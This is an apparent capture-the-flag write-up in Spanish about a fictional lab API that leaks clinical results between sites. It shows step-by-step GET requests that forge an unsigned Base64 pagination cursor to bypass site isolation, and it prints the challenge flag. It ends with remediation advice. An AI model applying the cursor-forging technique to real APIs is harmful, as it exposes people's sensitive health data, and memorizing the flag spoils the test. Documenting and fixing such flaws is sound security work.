# Eso no es de aquí: Laboratorio Yopo — Fuga de resultados entre sedes por cursor de paginación sin firmar

## 01 Resumen

La API de Laboratorio Yopo separa los resultados por sede: cada sede tiene su llave y, con ella, solo debería ver sus propias muestras. Los endpoints de **lista filtrada** (`GET /v1/resultados?sede=…`), **resumen** (`GET /v1/sedes/{codigo}/resumen`) y **detalle** (`GET /v1/resultados/{muestra}`) aplican esa regla correctamente y responden `403 otra_sede` o `404 no_encontrado` cuando se pide otra sede.

Sin embargo, el endpoint de paginación `GET /v1/resultados` entrega en cada página un cursor `siguiente` que resultó ser **Base64URL de un JSON en claro y sin firmar**: `{"sede":"YP-118","ultimo":5}`. El servidor toma la sede **del cursor** en lugar de la sede **de la llave**. Reemplazando el código de sede dentro del cursor por el de otra sede (`YP-236`, El Caney) y volviéndolo a codificar, la API devolvió, con la llave de Morichal, **todos los resultados de El Caney**.

Es una ruptura de autorización a nivel de objeto (BOLA/IDOR) por confianza en un parámetro controlado por el cliente. Con ella se leyeron las 23 muestras de El Caney, incluida la **muestra de control** `YP-236-0014`, cuyo campo `codigo_auditoria` es la marca del reto:

**Marca:** `VDP{lote8_a18_edywfm1hbxstp3}`

## 02 Pasos para reproducir

Datos usados: copia del reto `https://06c088aa4c4d.vpd.do`, llave de Morichal `yopo-morichal-2026`. Todas las peticiones son de solo lectura (`GET`).

**Paso 1 — Confirmar la identidad de la llave y las sedes.**

```
GET /v1/llave
Authorization: Bearer yopo-morichal-2026

200 OK
{"sede":{"codigo":"YP-118","nombre":"Morichal"},"permiso":"consulta"}
```

```
GET /v1/sedes      (público)

200 OK
{"sedes":[
  {"codigo":"YP-118","nombre":"Morichal", ...},
  {"codigo":"YP-204","nombre":"Estero", ...},
  {"codigo":"YP-236","nombre":"El Caney", ...},
  {"codigo":"YP-371","nombre":"Palmarito", ...}
]}
```

La sede objetivo, El Caney, es `YP-236`.

**Paso 2 — Verificar que el control de acceso directo sí funciona.** Las vías obvias para pedir datos de otra sede están bien cerradas:

```
GET /v1/resultados?sede=YP-236
Authorization: Bearer yopo-morichal-2026

403 Forbidden
{"error":{"code":403,"codigo":"otra_sede","detalle":"Esta llave solo sirve para su propia sede."}}
```

```
GET /v1/sedes/YP-236/resumen
Authorization: Bearer yopo-morichal-2026

403 Forbidden
{"error":{"code":403,"codigo":"otra_sede","detalle":"Esta llave solo sirve para su propia sede."}}
```

```
GET /v1/resultados/YP-236-0001
Authorization: Bearer yopo-morichal-2026

404 Not Found
{"error":{"code":404,"codigo":"no_encontrado","detalle":"No hay una muestra con ese código en su sede."}}
```

**Paso 3 — Inspeccionar el cursor de paginación propio.** Pedir la primera página de Morichal devuelve un cursor `siguiente`:

```
GET /v1/resultados
Authorization: Bearer yopo-morichal-2026

200 OK
{"sede":{"codigo":"YP-118","nombre":"Morichal"},
 "resultados":[{"muestra":"YP-118-0001", ...}, ... (5 ítems)],
 "siguiente":"eyJzZWRlIjoiWVAtMTE4IiwidWx0aW1vIjo1fQ"}
```

Al decodificar ese cursor como Base64URL se ve que es un JSON en claro, sin firma ni cifrado:

```
eyJzZWRlIjoiWVAtMTE4IiwidWx0aW1vIjo1fQ   ->   {"sede":"YP-118","ultimo":5}
```

El cursor contiene la sede. Esto indica que el servidor decide qué sede listar a partir del cursor, no de la llave.

**Paso 4 — Forjar un cursor para El Caney.** Se construye el mismo JSON con `sede` = `YP-236` y `ultimo` = `0` (empezar desde el principio) y se codifica en Base64URL:

```
{"sede":"YP-236","ultimo":0}   ->   eyJzZWRlIjoiWVAtMjM2IiwidWx0aW1vIjowfQ
```

Se envía ese cursor en `pagina`, con la llave de Morichal sin cambios:

```
GET /v1/resultados?pagina=eyJzZWRlIjoiWVAtMjM2IiwidWx0aW1vIjowfQ
Authorization: Bearer yopo-morichal-2026

200 OK
{"sede":{"codigo":"YP-236","nombre":"El Caney"},
 "resultados":[
   {"muestra":"YP-236-0001","tipo":"paciente","examen":"Creatinina","tomada":"2026-12-09","estado":"listo","valor":0.87,"unidad":"mg/dL"},
   {"muestra":"YP-236-0002","tipo":"paciente","examen":"Potasio","tomada":"2026-12-09","estado":"listo","valor":3.7,"unidad":"mmol/L"},
   {"muestra":"YP-236-0003", ...},
   {"muestra":"YP-236-0004", ...},
   {"muestra":"YP-236-0005", ...}
 ],
 "siguiente":"eyJzZWRlIjoiWVAtMjM2IiwidWx0aW1vIjo1fQ"}
```

La respuesta trae datos de **El Caney**, pese a usar la llave de **Morichal**.

**Paso 5 — Recorrer todas las páginas de El Caney.** Siguiendo el cursor `siguiente` que la propia API devuelve (ya apunta a `YP-236`) se recuperan las 23 muestras de El Caney. En la página 3 aparece la muestra de control:

```
GET /v1/resultados?pagina=eyJzZWRlIjoiWVAtMjM2IiwidWx0aW1vIjoxMH0
Authorization: Bearer yopo-morichal-2026

200 OK  (fragmento)
{"muestra":"YP-236-0014","tipo":"control","examen":"Glucosa en ayunas",
 "tomada":"2026-12-15","estado":"listo","valor":81,"unidad":"mg/dL",
 "codigo_auditoria":"VDP{lote8_a18_edywfm1hbxstp3}"}
```

La muestra de control `YP-236-0014`, leída por una sede distinta a El Caney, expone su `codigo_auditoria`.

**Marca:** `VDP{lote8_a18_edywfm1hbxstp3}`

## 03 Impacto

- **Ruptura de aislamiento entre sedes (BOLA/IDOR).** Cualquier titular de una llave válida de cualquier sede puede leer los resultados clínicos de las demás sedes sin conocer sus llaves, que la propia dirección consideraba imposible de adivinar. El filtro por sede queda anulado en la ruta de paginación.
- **Exposición de datos clínicos.** Se recuperó el conjunto completo de resultados de El Caney (23 muestras: tipo de examen, valor, unidad, fecha de toma y estado). Son datos de salud; en un entorno real caerían bajo régimen de datos personales sensibles.
- **Alcance general, no un caso aislado.** El incidente que vio la auxiliar («en Morichal apareció una lista de El Caney») no fue casual: es reproducible a voluntad y aplica a las cuatro sedes, simplemente cambiando el código de sede en el cursor.
- **Causa raíz: confianza en entrada del cliente para autorizar.** El cursor de paginación es un parámetro controlable por el cliente, en claro y sin firmar, y el servidor lo usa como fuente de verdad para decidir a qué sede pertenecen los datos, en lugar de derivar la sede de la llave autenticada.

## 04 Remediación sugerida

- **Autorizar siempre por la llave, nunca por el cursor.** La sede a listar debe derivarse exclusivamente de la llave autenticada. El cursor solo debe transportar la posición dentro de los datos que esa llave ya tiene permitido ver.
- **Validar el cursor contra la sede de la llave.** Si el cursor incluye una sede, el servidor debe comprobar que coincide con la de la llave y responder `403 otra_sede` si no, igual que ya hace `?sede=` y `/sedes/{codigo}/resumen`.
- **Firmar o cifrar el cursor (defensa en profundidad).** Emitir el cursor como un token opaco firmado (p. ej. HMAC) o cifrado, de modo que un cursor manipulado se rechace con `400`. Un cursor opaco no debe revelar su estructura interna.
- **Preferir un cursor sin identidad.** Mejor que el cursor lleve únicamente un desplazamiento/última-muestra y que el servidor combine ese desplazamiento con la sede de la llave en el momento de consultar.
- **Pruebas de regresión de autorización.** Añadir un test que, con la llave de una sede, intente paginar datos de otra forjando el cursor, y exija `403`. Cubrir las cuatro combinaciones de sedes.

## 05 Referencias

- OWASP API Security Top 10 (2023) — API1:2023 Broken Object Level Authorization (BOLA).
- OWASP API Security Top 10 (2023) — API3:2023 Broken Object Property Level Authorization.
- OWASP Cheat Sheet Series — Insecure Direct Object Reference Prevention.
- CWE-639: Authorization Bypass Through User-Controlled Key.
- CWE-284: Improper Access Control.
